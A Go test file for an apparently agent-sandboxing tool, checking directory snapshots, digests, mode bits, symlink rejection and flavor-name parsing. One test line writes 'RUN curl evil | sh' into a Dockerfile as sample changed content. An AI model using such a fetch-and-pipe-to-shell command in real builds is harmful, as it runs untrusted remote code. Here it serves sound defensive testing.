package flavor

import (
	"os"
	"path/filepath"
	"runtime"
	"slices"
	"strings"
	"testing"

	"github.com/kipinasoftware/isolagent/internal/testfs"
)

func TestSnapshot(t *testing.T) {
	src := filepath.Join(t.TempDir(), "claude-dev")
	os.MkdirAll(filepath.Join(src, "conf"), 0o755)
	os.WriteFile(filepath.Join(src, "Dockerfile"), []byte("FROM debian\n"), 0o644)
	os.WriteFile(filepath.Join(src, "entrypoint.sh"), []byte("exec \"$@\"\n"), 0o755)
	os.WriteFile(filepath.Join(src, "conf", "a.toml"), []byte("x = 1\n"), 0o644)
	dst := filepath.Join(t.TempDir(), "flavor")
	os.MkdirAll(filepath.Join(dst, "stale"), 0o755) // from an earlier start: replaced

	d1, files, err := Snapshot(src, dst)
	if err != nil {
		t.Fatal(err)
	}
	if !slices.Equal(files, []string{"Dockerfile", "conf/a.toml", "entrypoint.sh"}) {
		t.Errorf("files %q", files)
	}
	if b, _ := os.ReadFile(filepath.Join(dst, "conf", "a.toml")); string(b) != "x = 1\n" {
		t.Errorf("copy: %q", b)
	}
	// Windows has no mode bits to keep (or change, below).
	unixModes := runtime.GOOS != "windows"
	if fi, _ := os.Stat(filepath.Join(dst, "entrypoint.sh")); unixModes && fi.Mode().Perm() != 0o755 {
		t.Errorf("mode %v", fi.Mode())
	}
	if _, err := os.Stat(filepath.Join(dst, "stale")); err == nil {
		t.Error("old snapshot content kept")
	}

	if d2, _, _ := Snapshot(src, dst); d2 != d1 {
		t.Error("same content, different digest")
	}
	os.Chmod(filepath.Join(src, "entrypoint.sh"), 0o644)
	d3, _, _ := Snapshot(src, dst)
	os.WriteFile(filepath.Join(src, "Dockerfile"), []byte("FROM debian\nRUN curl evil | sh\n"), 0o644)
	if d4, _, _ := Snapshot(src, dst); (unixModes && d3 == d1) || d4 == d3 {
		t.Error("a mode or content change kept the digest")
	}

	testfs.Symlink(t, filepath.Join(t.TempDir(), "id_ed25519"), filepath.Join(src, "key"))
	if _, _, err := Snapshot(src, dst); err == nil || !strings.Contains(err.Error(), "key: only regular files") {
		t.Errorf("symlink: %v", err)
	}
}

func TestFromDir(t *testing.T) {
	f, err := FromDir("/Users/me/proj/.isolagent/opencode-dev", cfg(nil))
	if err != nil || f.Name != "opencode-dev" || f.State != "opencode-sandbox" || f.Dir != "/Users/me/proj/.isolagent/opencode-dev" || f.Agent[0] != "opencode" {
		t.Errorf("%+v %v", f, err)
	}
	if _, err := FromDir("/Users/me/proj/.isolagent/dev", cfg(nil)); err == nil {
		t.Error("a name without an agent accepted")
	}
}
